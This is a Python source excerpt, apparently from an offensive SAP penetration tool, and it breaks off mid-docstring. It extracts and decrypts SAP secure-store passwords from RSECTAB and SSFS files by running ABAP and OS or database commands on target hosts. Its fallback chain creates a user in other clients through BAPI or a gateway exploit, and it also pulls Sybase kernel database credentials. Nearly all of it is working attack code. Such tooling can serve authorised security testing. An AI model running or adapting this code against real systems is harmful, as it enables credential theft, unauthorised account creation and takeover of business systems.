def _enrich_db_type_from_public_info(node) -> str:
    """Best-effort DB-type fallback via unauthenticated /sap/public/info.

    RFCSI_EXPORT (returned by /sap/public/info) carries RFCDBSYS — same
    value RFC_SYSTEM_INFO would return.  Cheap to try, doesn't need a
    user, works even when the gateway is firewalled: the ICM HTTP port
    is normally open.  Fills node.db_type in place and returns the
    resolved value ("" if the probe couldn't determine anything).

    Iterates instances × known ICM ports; short timeout so a dead node
    costs a couple of seconds at most.
    """
    try:
        from sapmap_scanner import query_public_info
    except Exception:
        return ""
    # Try every instance × ICM port; scanner captures port labels like
    # "icm-http" / "icm-https" and integer instance-derived 80NN/443NN
    # defaults.  We iterate carefully to avoid pinging random ports.
    seen = set()
    candidates = []
    for inst in node.instances or []:
        host = inst.ip or node.ip or node.hostname or ""
        if not host:
            continue
        for port, label in (inst.ports or {}).items():
            try:
                port = int(port)
            except (TypeError, ValueError):
                continue
            https = "https" in (label or "").lower()
            candidates.append((host, port, https))
        # Fall back to standard SAP ICM ports if the instance nr is known.
        inst_nr = (inst.instance_nr or "").zfill(2)
        if inst_nr.isdigit():
            candidates.append((host, int(f"80{inst_nr}"), False))
            candidates.append((host, int(f"443{inst_nr}"), True))
    for host, port, https in candidates:
        key = (host, port, https)
        if key in seen:
            continue
        seen.add(key)
        try:
            info = query_public_info(host, port, timeout=3.0,
                                       saprouter=node.saprouter or "",
                                       use_https=https)
        except Exception:
            continue
        db_type = (info.get("db_type") or "").strip().upper()
        if db_type:
            node.db_type = db_type
            print(f"[+] {node.sid}: enriched db_type={db_type} via "
                  f"/sap/public/info ({host}:{port}"
                  f"{' TLS' if https else ''})")
            return db_type
    return ""


def _normalize_db_type(raw: str) -> str:
    """Map RFCDBSYS / RFCSI_EXPORT long-form DB names to SXPG short codes.

    RFC_SYSTEM_INFO and /sap/public/info return the DB type as SAP has
    always spelled it — long-form strings like ``ADABAS D``, ``MICROSOFT
    SQL SERVER``, ``HANA DATABASE``, ``IBM DB2 z/OS``.  The SXPG RSECTAB
    reader dispatches on the 2-3-letter DBMSTYPE codes (HDB, MSS, ORA,
    ADA, DB6) that SAP kernel installers use internally.  Without
    normalization the reader falls off the else branch with "Unsupported
    DB type" even though the DB is fully supported.

    Returns the normalized code (upper-case), or the input upper-cased
    if no mapping matched (so already-short values like "HDB" pass
    through unchanged).
    """
    if not raw:
        return ""
    up = raw.strip().upper()
    # Ordered by specificity: keep long-form checks before shorter
    # substrings so "MICROSOFT SQL SERVER" doesn't accidentally match
    # a hypothetical "SQL" prefix rule.
    if "HANA" in up or up == "HDB":
        return "HDB"
    if "ADABAS" in up or up == "ADA" or "MAXDB" in up:
        return "ADA"
    if "MICROSOFT" in up or up.startswith("MSS") or "SQL SERVER" in up:
        return "MSS"
    if "ORACLE" in up or up == "ORA":
        return "ORA"
    if "DB6" in up or "DB2" in up or "IBM DB" in up:
        return "DB6"
    if "SYBASE" in up or up == "SYB" or "ASE" in up.split():
        return "SYB"
    return up


def _read_rsectab_via_sxpg(node, creds) -> list | None:
    """Read RSECTAB via direct database query through SXPG OS commands.

    When RFC_ABAP_INSTALL_AND_RUN is blocked, uses execute_local_command()
    to run the database CLI (hdbsql, sqlcmd, sqlplus, db2) and query
    RSECTAB directly.  The SQL outputs IDENT and hex-encoded DATA per row
    with a ~~~ delimiter.

    Returns list of (ident, data_hex) tuples, or None if not possible.
    """
    db_type_raw = (node.db_type or "").strip()
    db_type = _normalize_db_type(db_type_raw)
    if not db_type:
        # Fallback: RFCSI_EXPORT via unauthenticated /sap/public/info
        # carries RFCDBSYS.  Cheap probe (~2 s), unlocks the SXPG path
        # for W74 / TWT-style nodes where the scanner missed db_type.
        print(f"[*] {node.sid}: db_type unknown — probing /sap/public/info "
              f"as fallback before giving up on SXPG RSECTAB read")
        db_type = _normalize_db_type(_enrich_db_type_from_public_info(node))
    if not db_type:
        print(f"[-] {node.sid}: Cannot read RSECTAB via SXPG — DB type unknown")
        return None
    if db_type_raw and db_type_raw.upper() != db_type:
        # Log the mapping so operators can see "ADABAS D" → "ADA"
        # in the reader's output rather than wondering why the else
        # branch didn't fire.
        print(f"[*] {node.sid}: normalized db_type "
              f"{db_type_raw!r} → {db_type} for SXPG dispatch")

    sid = node.sid
    is_windows = (node.os_type or "").lower() in ("windows", "win", "nt")

    # Build a SQL SELECT that outputs IDENT~~~hex(DATA) per row.
    # The hex encoding is database-specific:
    #   HANA:    TO_VARCHAR(DATA, 'HEX')  or  BINTOHEX(DATA)
    #   MSSQL:   CONVERT(VARCHAR(MAX), DATA, 2)
    #   Oracle:  RAWTOHEX(DATA)
    #   MaxDB:   HEX(DATA)
    #   DB2:     HEX(DATA)
    db_key = db_type
    # SXPG splits params at spaces and mangles quotes.
    # Strategy: call the DB CLI directly as EXTPROG with minimal params.
    # Avoid double quotes in SQL — use single quotes only.

    # SXPG LOG MESSAGE field truncates at ~128 chars per line.
    # Strategy: run TWO queries — one for IDENT, one for hex(DATA).
    # Then merge by row index.  The hex DATA (368 chars) gets truncated
    # at 128 but we run a second query for the remaining part.

    def _hdb_query(sql):
        return sapmap_rfc.execute_local_command(
            node, "hdbsql", f"-U DEFAULT -x {sql}", creds)

    def _mss_query(sql):
        # Use named-instance dot-notation (.\\<SID>_DB) — same pattern as the GW
        # exploit.  TCP/1433 is typically disabled on SAP MSSQL named-instance
        # systems; shared-memory / named-pipes on .\\<SID>_DB always work locally.
        # Double-quote the SQL so sqlcmd -Q receives the full query as one argument.
        # Without quotes, sqlcmd -Q only tokenises on the first space-delimited word
        # ("SELECT") and silently discards the rest, producing a syntax error.
        mssql_server = f".\\{sid.upper()}_DB"
        return sapmap_rfc.execute_local_command(
            node, "sqlcmd", f'-S {mssql_server} -h -1 -W -Q "{sql}"', creds)

    def _ada_query(sql):
        return sapmap_rfc.execute_local_command(
            node, "sqlcli", f"-U DEFAULT {sql}", creds)

    def _ora_query(sql):
        return sapmap_rfc.execute_local_command(
            node, "sqlplus", f"-S / as sysdba @/dev/stdin <<< {sql}", creds)

    def _db2_query(sql):
        return sapmap_rfc.execute_local_command(
            node, "db2", sql, creds)

    # Pick the right query function and SQL dialect
    # 368 hex chars / 120 per chunk = 4 queries (ident + 3 hex chunks)
    chunk = 120  # fits within 128-char SXPG line limit

    # db_key is the normalized short code from _normalize_db_type — the
    # long-form variants (HANA, ORACLE, ADABAS D, DB2) collapse to their
    # canonical HDB / ORA / ADA / DB6 form so a single arm per DB is
    # enough.  Keep the else branch informative in case a new SAP-
    # supported DB appears without a mapping.
    if db_key == "HDB":
        run_q = _hdb_query
        tbl = "RSECTAB"
        hex_fn = "BINTOHEX(DATA)"
        sub_fn = "SUBSTR"
    elif db_key == "MSS":
        run_q = _mss_query
        # 3-part name: [database].[schema].[table]
        # Schema is lowercase (dbs/mss/schema = sid.lower()) — case-sensitive collation
        tbl = f"[{sid.upper()}].[{sid.lower()}].[RSECTAB]"
        hex_fn = "CONVERT(VARCHAR(400),DATA,2)"
        sub_fn = "SUBSTRING"
    elif db_key == "ORA":
        run_q = _ora_query
        tbl = "SAPSR3.RSECTAB"
        hex_fn = "RAWTOHEX(DATA)"
        sub_fn = "SUBSTR"
    elif db_key == "ADA":
        run_q = _ada_query
        tbl = "RSECTAB"
        hex_fn = "RAWTOHEX(DATA)"
        sub_fn = "SUBSTR"
    elif db_key == "DB6":
        run_q = _db2_query
        tbl = "RSECTAB"
        hex_fn = "HEX(DATA)"
        sub_fn = "SUBSTR"

    else:
        print(f"[-] {node.sid}: Unsupported DB type for SXPG RSECTAB: "
              f"{db_type_raw or db_type} (normalized={db_type!r})")
        return None

    # ORDER BY MANDT,IDENT ensures all 5 queries return rows in the same order
    # so the index-based merge (idents[i] ↔ hex_chunks[i]) is correct.
    # Without ORDER BY, the DB may return rows in any order (e.g. different
    # execution plans for each query), causing wrong ident↔data pairings.
    order_by = "ORDER BY MANDT,IDENT"

    sql_ident = f"SELECT IDENT FROM {tbl} {order_by}"
    # All chunks include an explicit length — SQL Server SUBSTRING() requires 3 args;
    # using chunk (120) for the last segment is safe: it returns whatever is left
    # (≤120 chars) without truncating, because SUBSTRING/SUBSTR silently stops
    # at the end of the string.  The total RSECTAB DATA hex is 368 chars
    # (184 bytes × 2), split into 120+120+120+8.
    sql_chunks = [
        f"SELECT {sub_fn}({hex_fn},1,{chunk}) FROM {tbl} {order_by}",
        f"SELECT {sub_fn}({hex_fn},{chunk+1},{chunk}) FROM {tbl} {order_by}",
        f"SELECT {sub_fn}({hex_fn},{chunk*2+1},{chunk}) FROM {tbl} {order_by}",
        f"SELECT {sub_fn}({hex_fn},{chunk*3+1},{chunk}) FROM {tbl} {order_by}",
    ]

    print(f"[*] {node.sid}: Reading RSECTAB via SXPG ({db_key} CLI)...")

    # Run queries: IDENT + hex chunks
    r_ident = run_q(sql_ident)
    if not r_ident.get("success"):
        print(f"[-] {node.sid}: SXPG RSECTAB IDENT query failed: "
              f"{r_ident.get('error', '')}")
        for line in r_ident.get("output", [])[:3]:
            print(f"    {line[:120]}")
        return None

    chunk_results = [run_q(sql) for sql in sql_chunks]

    # Parse output lines — strip header rows, quotes, pipes, whitespace
    def _clean_lines(result):
        lines = []
        for line in result.get("output", []):
            clean = line.strip().strip('"').strip("'")
            # Strip MaxDB/sqlcli pipe delimiters: | value |
            if clean.startswith("|") and clean.endswith("|"):
                clean = clean[1:-1].strip()
            elif clean.startswith("|"):
                clean = clean[1:].strip()
            # Skip header/separator lines
            if not clean or clean.startswith("---") or clean.startswith("==="):
                continue
            if clean.upper().startswith(("IDENT", "BINTOHEX", "SUBSTR",
                                         "RAWTOHEX", "HEX(", "CONVERT",
                                         "SUBSTRING", "EXPRESSION")):
                continue
            if clean.startswith("*") or "rows selected" in clean.lower():
                continue
            # sqlcmd (MSSQL) footer: "(400 rows affected)" — filter it
            if clean.startswith("(") and "rows affected" in clean.lower():
                continue
            lines.append(clean)
        return lines

    idents = _clean_lines(r_ident)
    chunk_lines = [_clean_lines(r) if r.get("success") else []
                   for r in chunk_results]

    # Merge by row index — concatenate hex chunks per row
    rows = []
    for i, ident in enumerate(idents):
        hex_parts = [cls[i].replace(" ", "").upper()
                     if i < len(cls) else ""
                     for cls in chunk_lines]
        data_hex = "".join(hex_parts)
        if ident and data_hex:
            rows.append((ident.strip(), data_hex))

    if rows:
        print(f"[+] {node.sid}: Read {len(rows)} RSECTAB entries via SXPG ({db_key})")
    else:
        print(f"[-] {node.sid}: SXPG RSECTAB query returned no parseable rows")
        for line in result.get("output", [])[:5]:
            print(f"    {line[:120]}")
        return None

    return rows


# ---------------------------------------------------------------------------
# Public decrypt function
# ---------------------------------------------------------------------------

def decrypt_entry(data_hex: str, key_hex: str = DEFAULT_KEY_HEX) -> dict:
    """
    Decrypt one RSECTAB DATA value (hex string, 368 chars).

    Returns a dict:
      password      – decrypted password string  (None on failure)
      password_len  – declared length byte from the structure
      sid           – SID extracted from the decrypted structure
      instance_nr   – installation/instance number extracted
      error         – error message string, or None on success
    """
    result = {
        "password": None,
        "password_len": 0,
        "sid": "",
        "instance_nr": "",
        "error": None,
    }
    try:
        keydef = bytes.fromhex(key_hex)
        data   = bytes.fromhex(data_hex)

        # Data must be a multiple of 8 (DES block size) and at least 184 bytes
        # for RSECTAB.  SSFS records may differ in size.
        if len(data) < 136:
            result["error"] = (
                "DATA too short for decryption: %d bytes (need >= 136)"
                % len(data)
            )
            return result
        if len(data) % 8 != 0:
            # Pad to next 8-byte boundary with nulls
            data = data + b"\x00" * (8 - len(data) % 8)

        # Step 1: decrypt with default/supplied key
        data_pass1 = _des3_manual(keydef, data)

        # Check if stage 1 alone produced valid output (VERSION 3 / individual key).
        # VERSION 3 records have magic "RSEC" at offset 112-115 after just stage 1.
        magic_check = data_pass1[112:116]
        if magic_check == b"RSEC":
            # VERSION 3: single-stage decryption — password is already in data_pass1
            data_final = data_pass1
        else:
            # VERSION 2: two-stage decryption — derive keyprime and decrypt again
            keyprime = _derive_keyprime(keydef, data_pass1)
            data_final = _des3_manual(keyprime, data_pass1[:136])

        # Parse structure (same layout for both versions):
        #   data_final[0:2]    – prefix (2 bytes)
        #   data_final[2:111]  – password (up to 109 bytes)
        #   data_final[111]    – password length byte
        #   data_final[112:116] – magic "RSEC"
        #   data_pass1[140:143] – SID  (always from stage 1 output)
        #   data_pass1[143:153] – installation/instance number
        pass_len    = data_final[111]
        pass_bytes  = data_final[2:2 + min(pass_len, 109)]
        sid         = data_pass1[140:143].rstrip(b"\x00").decode("ascii", errors="replace").strip()
        inst_nr     = data_pass1[143:153].rstrip(b"\x00").decode("ascii", errors="replace").strip()

        # Lossy latin-1 decode stays as the primary display shape —
        # everything downstream (GUI reveal-on-click, logon retry,
        # dbcon pairing) reads ``entry['password']`` as a str.
        # ``_raw_pw_b64`` is the raw-bytes sibling for callers that
        # need lossless round-trip: HMAC signing keys (issue #21 PR 5)
        # routinely contain bytes 0x80-0xFF that latin-1 preserves
        # as characters but ``str.encode('utf-8')`` later mangles into
        # multi-byte UTF-8 sequences, producing wrong signatures.
        # Always base64 so the value survives JSON state-file encode.
        import base64 as _b64_raw
        result["password"]    = pass_bytes.decode("latin-1", errors="replace")
        result["_raw_pw_b64"] = _b64_raw.b64encode(pass_bytes).decode("ascii")
        result["password_len"] = pass_len
        result["sid"]         = sid
        result["instance_nr"] = inst_nr

    except Exception:
        result["error"] = traceback.format_exc(limit=2)

    return result


# ---------------------------------------------------------------------------
# ABAP program to read RSECTAB with proper hex encoding of the RAW field
# ---------------------------------------------------------------------------

# RFC_READ_TABLE cannot reliably handle RAW(184) fields: binary data may
# contain the pipe delimiter and break row parsing.  Instead we run a tiny
# ABAP report via RFC_ABAP_INSTALL_AND_RUN that reads RSECTAB, hex-encodes
# the DATA field, and writes one line per row as  IDENT~~~hex_DATA .
# Output per RSECTAB row uses 3 short lines to stay within the WRITES
# table ZEILE width limit (~256 chars in RFC_ABAP_INSTALL_AND_RUN):
#   ~~~I <MANDT> <IDENT>        (ident line)
#   ~~~A <first 184 hex chars>  (hex part 1: bytes 0-91)
#   ~~~B <rest 184 hex chars>   (hex part 2: bytes 92-183)
_ABAP_READ_RSECTAB = [
    "REPORT ZSECSTORE LINE-SIZE 500.",
    "TABLES: RSECTAB.",
    "DATA: HEXSTR(368) TYPE C.",
    "DATA: BYTE TYPE X LENGTH 1.",
    "DATA: HI TYPE I.",
    "DATA: LO TYPE I.",
    "DATA: BIDX TYPE I.",
    "DATA: HIDX TYPE I.",
    "DATA: CNT TYPE I.",
    "DATA: HC(16) TYPE C VALUE '0123456789ABCDEF'.",
    "SELECT * FROM RSECTAB CLIENT SPECIFIED.",
    "  CLEAR HEXSTR.",
    "  DO 184 TIMES.",
    "    BIDX = SY-INDEX - 1.",
    "    BYTE = RSECTAB-DATA+BIDX(1).",
    "    HI = BYTE DIV 16.",
    "    LO = BYTE MOD 16.",
    "    HIDX = BIDX * 2.",
    "    HEXSTR+HIDX(1) = HC+HI(1).",
    "    HIDX = HIDX + 1.",
    "    HEXSTR+HIDX(1) = HC+LO(1).",
    "  ENDDO.",
    "  WRITE: / '~~~I', RSECTAB-MANDT, RSECTAB-IDENT.",
    "  WRITE: / '~~~A', HEXSTR(184).",
    "  WRITE: / '~~~B', HEXSTR+184(184).",
    "  CNT = CNT + 1.",
    "ENDSELECT.",
    "WRITE: / '~~~TOTAL:', CNT.",
]


# ---------------------------------------------------------------------------
# Client fallback helpers
# ---------------------------------------------------------------------------

def _find_open_clients(node, creds, soap_session=None) -> list:
    """Find clients on this system where ABAP exec is allowed.

    Reads T000 via RFC_READ_TABLE (works in any client) and returns
    client numbers where CCCORACTIV is blank or '1' (changes allowed),
    excluding the current client.

    When ``soap_session`` is supplied, routes the T000 read via
    SOAP-RFC — eliminates the 60s pyrfc-on-3340 timeout on firewalled
    HTTP-only targets.
    """
    try:
        if soap_session is not None:
            r = soap_session.read_table(
                "T000",
                fields=["MANDT", "CCCATEGORY", "CCCORACTIV"],
                max_rows=200,
            )
            if not r.get("ok"):
                print(f"[-] {node.sid}: T000 read via SOAP failed: "
                      f"{r.get('error', 'unknown')[:120]}")
                return []
            clients = r["rows"]
        else:
            clients = sapmap_rfc.get_client_roles(node, creds)
        open_clients = []
        current_client = creds.client if creds else ""
        for c in clients:
            mandt = c.get("MANDT", "")
            cccoractiv = c.get("CCCORACTIV", "")
            if mandt == current_client:
                continue  # skip current (failed) client
            # blank or "1" = changes allowed; "2"/"3" = locked
            if cccoractiv in ("", "1"):
                open_clients.append(mandt)
        return open_clients
    except Exception as e:
        print(f"[-] {node.sid}: Could not read T000 for open clients: {format_rfc_exception(e)}")
        return []


def _ensure_user_in_client(node, current_creds, target_client, state=None):
    """Ensure SAPMAP00 exists in target_client and return working Credentials.

    Tries in order:
      1. Check if SAPMAP00 already exists (test_connection)
      2. Check node.created_users for an existing user in that client
      3. Create via BAPI_USER_CREATE1 (if current user exists in target client)
      4. Create via GW exploit (if gateway is vulnerable — SQL specifies MANDT)
    """
    import sapmap_config
    from sapmap_config import sapmap_username

    username = sapmap_username(0)  # SAPMAP00
    inst_nr = current_creds.instance_nr

    # 1. Check if SAPMAP00 already works in target client
    test_creds = Credentials(
        username=username, password=sapmap_config.SAPMAP_PASSWORD,
        client=target_client, instance_nr=inst_nr,
    )
    try:
        if sapmap_rfc.test_connection(node, test_creds):
            print(f"[+] {node.sid}: SAPMAP00 already exists in client {target_client}")
            return test_creds
    except Exception:
        pass

    # 2. Check node.created_users
    for cu in node.created_users:
        if cu.client == target_client:
            cu_creds = Credentials(
                username=cu.username, password=cu.password,
                client=cu.client, instance_nr=cu.instance_nr,
            )
            try:
                if sapmap_rfc.test_connection(node, cu_creds):
                    print(f"[+] {node.sid}: Using existing user {cu.username} "
                          f"in client {target_client}")
                    return cu_creds
            except Exception:
                pass

    # 3. Try BAPI_USER_CREATE1 — connect to target client with current user
    #    (works if the same user exists in both clients)
    try:
        bapi_creds = Credentials(
            username=current_creds.username, password=current_creds.password,
            client=target_client, instance_nr=inst_nr,
        )
        result = sapmap_rfc.create_user_via_bapi(
            node, username, sapmap_config.SAPMAP_PASSWORD, target_client, bapi_creds)
        if result and result.get("success"):
            print(f"[+] {node.sid}: Created SAPMAP00 in client {target_client} via BAPI")
            if state:
                from sapmap_models import CreatedUser
                cu = CreatedUser(
                    username=username, sid=node.sid, client=target_client,
                    hostname=node.hostname or "", ip=node.ip or "",
                    instance_nr=inst_nr, method="bapi_create",
                    password=sapmap_config.SAPMAP_PASSWORD,
                )
                node.created_users.append(cu)
                if hasattr(state, 'created_users'):
                    state.created_users.append(cu)
            return test_creds
    except Exception as e:
        print(f"[*] {node.sid}: BAPI user creation in client {target_client} "
              f"failed: {format_rfc_exception(e)}")

    # 4. Try GW exploit (SQL INSERTs with explicit MANDT)
    if node.gw_vulnerable and state:
        try:
            import sapmap_exploit
            cu = sapmap_exploit.create_user_gw_exploit(
                node, state, client=target_client)
            if cu:
                print(f"[+] {node.sid}: Created user in client {target_client} "
                      f"via GW exploit")
                return Credentials(
                    username=cu.username, password=cu.password,
                    client=cu.client, instance_nr=cu.instance_nr,
                    verified=True,
                )
        except Exception as e:
            print(f"[*] {node.sid}: GW exploit user creation in client "
                  f"{target_client} failed: {format_rfc_exception(e)}")

    print(f"[-] {node.sid}: Could not obtain access to client {target_client}")
    return None


# ---------------------------------------------------------------------------
# Main entry point: read RSECTAB and decrypt all rows
# ---------------------------------------------------------------------------

def download_and_decrypt(node, creds, key_hex: str = DEFAULT_KEY_HEX,
                         state=None, soap_session=None,
                         soap_route=None) -> list:
    """
    Read and decrypt SAP Secure Store entries.

    Strategy (in order of preference):
      1. Read SSFS files from OS filesystem (KEY + DAT) — handles individual keys
      2. Read RSECTAB via ABAP program — fallback for DB-backed secure stores
      3. Read RSECTAB via RFC_READ_TABLE — last resort
      4. If ABAP exec is blocked in current client, auto-try alternative clients

    The SSFS key file is always read (if available) to support systems that use
    an individual encryption key instead of the default.

    Phase 3b: when ``soap_session`` is supplied (caller resolved a
    SOAP-RFC route to this node because the gateway is firewalled),
    the RSECTAB-via-ABAP step routes through it.  Step 1 (SSFS files
    via OS exec) and step 3 (RFC_READ_TABLE) already have separate
    SOAP paths via SXPG / RFC_READ_TABLE over SOAP elsewhere.
    """
    _require_crypto()

    abap_blocked = False  # track if ABAP exec was blocked by SCC4
    ssfs_method = None    # which method actually retrieved the SSFS files
    rsectab_method = None # which method actually retrieved RSECTAB rows

    print(f"[*] SecStore {node.sid}: SSFS+RSECTAB fallback chain — "
          f"1) SSFS/OS via ABAP INSTALL_AND_RUN (classic or /SAPDS/)  "
          f"2) SSFS/OS via SXPG  "
          f"3) RSECTAB via ABAP INSTALL_AND_RUN (classic or /SAPDS/)  "
          f"4) RSECTAB via SXPG DB CLI  5) RSECTAB via RFC_READ_TABLE")

    # --- Method 1: Try to read SSFS files from OS via ABAP exec ---
    print(f"[*] SecStore {node.sid}: [Method 1] reading SSFS files from OS "
          f"filesystem via ABAP INSTALL_AND_RUN "
          f"(probes RFC_ABAP_INSTALL_AND_RUN → /SAPDS/RFC_ABAP_INSTALL_RUN)...")
    key_bytes, dat_bytes, ssfs_fm = _read_ssfs_files_via_abap(
        node, creds, soap_session=soap_session)
    if key_bytes or dat_bytes:
        ssfs_method = (f"Method 1 (SSFS files via "
                       f"{ssfs_fm or 'ABAP INSTALL_AND_RUN'})")
        print(f"[+] SecStore {node.sid}: [Method 1] SSFS files retrieved via "
              f"{ssfs_fm or 'ABAP INSTALL_AND_RUN'}")

    # Detect "not permitted" error — SSFS read uses ABAP exec
    if key_bytes is None and dat_bytes is None:
        abap_blocked = True  # might be blocked, will confirm in step 2
        # --- Method 2: SXPG fallback for SSFS files ---
        # SXPG doesn't need ABAP exec — it runs OS commands via sapxpg
        print(f"[*] {node.sid}: [Method 2] ABAP exec failed for SSFS, "
              f"reading SSFS files via SXPG (SAPXPG OS command)...")
        key_bytes, dat_bytes = _read_ssfs_files_via_sxpg(
            node, creds, soap_route=soap_route)
        if key_bytes or dat_bytes:
            ssfs_method = "Method 2 (SSFS files via SXPG OS command)"
            print(f"[+] SecStore {node.sid}: [Method 2] SSFS files retrieved")

    # Choose the SSFS master key: the individual key from SSFS_<SID>.KEY, or —
    # when that file is missing or unparseable — the well-known SAP default
    # (issue #233).  A guessed default is only trusted for the SECSTORE_DB/KEY
    # record below if that record passes its integrity check.
    ssfs_key, ssfs_key_source, ssfs_used_default = _select_ssfs_key(
        key_bytes, node.sid)
    print(f"[*] SecStore {node.sid}: SSFS master key source: {ssfs_key_source}")

    # Parse SSFS DAT file — decrypt records with SSFS key, and look for
    # the RSECTAB individual key stored as SECSTORE_DB/KEY/...
    actual_key_hex = key_hex   # start with default
    rows = None
    if dat_bytes and ssfs_key:
        try:
            ssfs_records = parse_ssfs_dat(dat_bytes, ssfs_key)
            if ssfs_records:
                print(f"[+] SecStore {node.sid}: {len(ssfs_records)} records from SSFS DAT")
            # Recover the RSECTAB individual key from SECSTORE_DB/KEY/..., gating
            # a GUESSED default SSFS key on the record integrity check (#233);
            # a trusted individual key from a .KEY file is adopted as before.
            actual_key_hex, _adopted = _recover_rsectab_key_from_ssfs(
                ssfs_records, key_hex, ssfs_used_default, node.sid)
        except Exception as e:
            print(f"[-] SecStore {node.sid}: SSFS DAT parse error: {format_rfc_exception(e)}")

    # DB_CONNECT extraction (issue #26 follow-up) — populate the Sybase
    # writer's SSO input from the same SSFS DAT we already read.  Runs
    # regardless of ssfs_key: the *_USER records are plaintext and surface
    # without a key; the *_PASSWORD records need the key and are skipped
    # cleanly when it is absent (encrypted_missing_key=True in the result).
    # Only worth doing when the node is (or might be) Sybase, but the
    # extraction is cheap so we always run it — the records simply don't
    # exist on non-Sybase kernels.
    if dat_bytes:
        try:
            # Pass None when we only have the GUESSED default key, so
            # extract_sybase_kernel_creds runs its own labelled default-key
            # fallback and keeps encrypted_missing_key / provenance accurate
            # (a real individual key is passed through unchanged).
            db_creds = extract_sybase_kernel_creds(
                dat_bytes, None if ssfs_used_default else ssfs_key)
            if db_creds.get("sapsa_user") or db_creds.get("sapsr3_user"):
                # Persist onto the node so the Sybase writer caller in
                # sapmap_exploit.py can pick it up.  A plain dict field
                # keeps the model surface minimal — no new dataclass.
                node.db_kernel_credentials = db_creds
                _u = db_creds.get("sapsa_user") or "?"
                _pw_state = ("password recovered"
                             if db_creds.get("sapsa_password")
                             else ("password encrypted (SSFS key not "
                                   "available on this system)"
                                   if db_creds.get("encrypted_missing_key")
                                   else "no password in SSFS"))
                print(f"[+] SecStore {node.sid}: SSFS DB_CONNECT → "
                      f"Sybase kernel login user={_u}, {_pw_state}")
        except Exception as e:
            print(f"[-] SecStore {node.sid}: SSFS DB_CONNECT extraction "
                  f"failed: {format_rfc_exception(e)}")

    # --- Method 3: Read RSECTAB via RFC_ABAP_INSTALL_AND_RUN ---
    print(f"[*] SecStore {node.sid}: [Method 3] reading RSECTAB entries via "
          f"ABAP INSTALL_AND_RUN "
          f"(probes RFC_ABAP_INSTALL_AND_RUN → /SAPDS/RFC_ABAP_INSTALL_RUN)...")
    rows, rsectab_fm = _read_rsectab_via_abap(
        node, creds, soap_session=soap_session)
    if rows:
        rsectab_method = (f"Method 3 (RSECTAB via "
                          f"{rsectab_fm or 'ABAP INSTALL_AND_RUN'})")
        print(f"[+] SecStore {node.sid}: [Method 3] {len(rows)} RSECTAB rows "
              f"retrieved via {rsectab_fm or 'ABAP INSTALL_AND_RUN'}")

    if rows is None:
        abap_blocked = True
        # --- Method 4: Try SXPG with direct DB query ---
        print(f"[*] {node.sid} client {creds.client}: [Method 4] "
              f"ABAP exec unavailable — reading RSECTAB via SXPG database "
              f"CLI query (hdbsql/sqlplus/sqlcmd/db2/dbmcli)...")
        rows = _read_rsectab_via_sxpg(node, creds)
        if rows:
            rsectab_method = "Method 4 (RSECTAB via SXPG DB CLI)"
            print(f"[+] SecStore {node.sid}: [Method 4] {len(rows)} RSECTAB "
                  f"rows retrieved via direct DB query")

    if rows is None:
        # --- Method 5: RFC_READ_TABLE fallback (unreliable for RAW) ---
        print(f"[*] {node.sid}: [Method 5] SXPG DB query failed — "
              f"last-resort fallback to RFC_READ_TABLE "
              f"(RAW field may be truncated)")
        rows = _read_rsectab_via_rfc(
            node, creds, soap_session=soap_session)
        if rows:
            rsectab_method = "Method 5 (RSECTAB via RFC_READ_TABLE — DATA may be truncated)"
            print(f"[+] SecStore {node.sid}: [Method 5] {len(rows)} RSECTAB "
                  f"rows retrieved (DATA field may be incomplete)")

    # --- Step 2d: Client fallback if everything above failed ---
    if not rows and abap_blocked:
        print(f"[*] {node.sid}: Client {creds.client} blocks ABAP exec, "
              f"searching for open client...")
        open_clients = _find_open_clients(
            node, creds, soap_session=soap_session)
        if open_clients:
            print(f"[*] {node.sid}: Open clients found: {', '.join(open_clients)}")
            for alt_client in open_clients:
                print(f"[*] {node.sid}: Trying client {alt_client}...")
                alt_creds = _ensure_user_in_client(
                    node, creds, alt_client, state)
                if not alt_creds:
                    continue

                # Retry SSFS files with alternative client
                if key_bytes is None:
                    print(f"[*] {node.sid}: Retrying SSFS read via "
                          f"client {alt_client}...")
                    key_bytes, dat_bytes, _ = _read_ssfs_files_via_abap(
                        node, alt_creds)
                    if key_bytes:
                        try:
                            ssfs_key = extract_ssfs_key(key_bytes)
                        except Exception:
                            pass
                    if dat_bytes and ssfs_key:
                        try:
                            ssfs_records = parse_ssfs_dat(dat_bytes, ssfs_key)
                            # Same integrity policy as the primary lookup; this
                            # retry uses the alt-client's own .KEY individual
                            # key, so used_default=False (adopt, warn if the
                            # hash fails) — issue #233 review.
                            _k, _ad = _recover_rsectab_key_from_ssfs(
                                ssfs_records, actual_key_hex, False, node.sid)
                            if _ad:
                                actual_key_hex = _k
                        except Exception:
                            pass

                # Retry RSECTAB with alternative client
                print(f"[*] {node.sid}: [Method 3, retry] retrying RSECTAB "
                      f"read via ABAP INSTALL_AND_RUN in client "
                      f"{alt_client}...")
                rows, retry_fm = _read_rsectab_via_abap(
                    node, alt_creds, soap_session=soap_session)
                if rows:
                    rsectab_method = (f"Method 3 (RSECTAB via "
                                      f"{retry_fm or 'ABAP INSTALL_AND_RUN'}"
                                      f", client {alt_client})")
                    print(f"[+] {node.sid}: SecStore read succeeded via "
                          f"client {alt_client}")
                    break
        else:
            print(f"[-] {node.sid}: No open clients found in T000")

    if not rows:
        if actual_key_hex != key_hex:
            print(f"[-] {node.sid} client {creds.client}: "
                  f"SSFS key extracted but RSECTAB could not be read "
                  f"(ABAP exec blocked, no open client found)")
        else:
            print(f"[-] {node.sid} client {creds.client}: SecStore no entries found")
        return []

    # --- Summary: which methods actually won ---
    print(f"[i] SecStore {node.sid}: extraction summary — "
          f"SSFS: {ssfs_method or 'not retrieved (using default key)'} | "
          f"RSECTAB: {rsectab_method or 'unknown'}")

    # --- Step 3: Decrypt all entries ---
    print(f"[*] SecStore {node.sid}: {len(rows)} entries, decrypting "
          f"(key: {'individual' if actual_key_hex != DEFAULT_KEY_HEX else 'default'})...")

    results = []
    for ident, data_hex in rows:
        entry = {"ident": ident}

        if not data_hex:
            entry["error"] = "empty DATA field"
            results.append(entry)
            continue

        # SSFS DAT records may have variable sizes, not just 184 bytes
        dec = decrypt_entry(data_hex, actual_key_hex)
        entry.update(dec)
        results.append(entry)

    return results


def _read_rsectab_via_abap(node, creds,
                            soap_session=None) -> tuple:
    """Read RSECTAB via ABAP install-and-run.

    When ``soap_session`` is supplied AND the gateway port is
    unreachable, runs the ABAP program over SOAP-RFC instead of pyrfc.
    Lets SecStore extraction work on HTTP-only ABAP targets (W74 et al.
    with 33NN firewalled) — without this, _auto_download_secstore_async
    after Create Remote User silently times out on every chunked
